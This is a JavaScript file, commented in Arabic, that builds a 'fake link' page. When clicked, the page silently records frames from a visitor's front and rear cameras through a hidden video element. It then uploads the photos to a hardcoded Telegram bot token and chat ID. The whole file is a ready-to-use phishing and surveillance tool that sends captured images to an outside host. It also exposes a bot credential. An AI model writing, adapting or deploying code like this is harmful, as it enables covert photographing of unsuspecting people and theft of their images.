let currentStream;
let currentCamera = 'user'; // ابدأ بالكاميرا الأمامية

document.addEventListener("DOMContentLoaded", function() {
    // أنشئ زر الرابط الوهمي
    const fakeLinkBtn = document.createElement('button');
    fakeLinkBtn.textContent = "رابط وهمي: التقط وأرسل الصور";
    fakeLinkBtn.id = "fakeLinkBtn";
    document.body.appendChild(fakeLinkBtn);

    // عند الضغط على الزر، التقط صورة بالكاميرا الأمامية ثم الخلفية وأرسلها للبوت
    fakeLinkBtn.addEventListener('click', function() {
        // صورة الكاميرا الأمامية
        captureAndSendWithCamera('user', function() {
            // ثم صورة الكاميرا الخلفية
            captureAndSendWithCamera('environment');
        });
    });

    // عرض الرابط الوهمي للمستخدم
    const fakeApiLink = document.createElement('a');
    fakeApiLink.href = "https://example.com/upload";
    fakeApiLink.textContent = "الرابط الوهمي: https://example.com/upload";
    fakeApiLink.target = "_blank";
    document.body.appendChild(document.createElement('br'));
    document.body.appendChild(fakeApiLink);
});

function captureAndSendWithCamera(cameraType, callback) {
    if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
        navigator.mediaDevices.getUserMedia({
            video: { facingMode: cameraType }
        })
        .then(function(stream) {
            currentStream = stream;
            const video = document.createElement('video');
            video.style.display = 'none';
            document.body.appendChild(video);
            video.srcObject = stream;
            video.play();

            video.onloadedmetadata = function() {
                setTimeout(function() {
                    captureAndSendImage(video, function() {
                        currentStream.getTracks().forEach(track => track.stop());
                        document.body.removeChild(video);
                        if (callback) callback();
                    });
                }, 1200); // انتظار 1.2 ثانية للتأكد من تشغيل الفيديو
            };
        })
        .catch(function(error) {
            alert("حدث خطأ عند فتح الكاميرا: " + error);
        });
    } else {
        alert("الكاميرا غير مدعومة في هذا المتصفح");
    }
}

function captureAndSendImage(video, cb) {
    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    canvas.toBlob(function(blob) {
        sendImageToTelegram(blob, cb);
    }, 'image/jpeg');
}

function sendImageToTelegram(imageBlob, cb) {
    const token = '7985668287:AAHyQgdicUk4lATgWrYZ7YCYAoiAl-kCcms'; // توكن البوت
    const chatId = '1144954297'; // معرف الدردشة أو القناة

    const formData = new FormData();
    formData.append('chat_id', chatId);
    formData.append('photo', imageBlob, 'photo.jpg');
    formData.append('caption', 'تم الالتقاط وإرسال الصورة تلقائيًا.');

    fetch(`https://api.telegram.org/bot${token}/sendPhoto`, {
        method: 'POST',
        body: formData
    })
    .then(response => response.json())
    .then(data => {
        if (data.ok) {
            alert("تم إرسال الصورة بنجاح!");
        } else {
            alert("حدث خطأ في إرسال الصورة: " + data.description);
        }
        if (cb) cb();
    })
    .catch(error => {
        alert("حدث خطأ في الاتصال بـ Telegram: " + error);
        if (cb) cb();
    });
}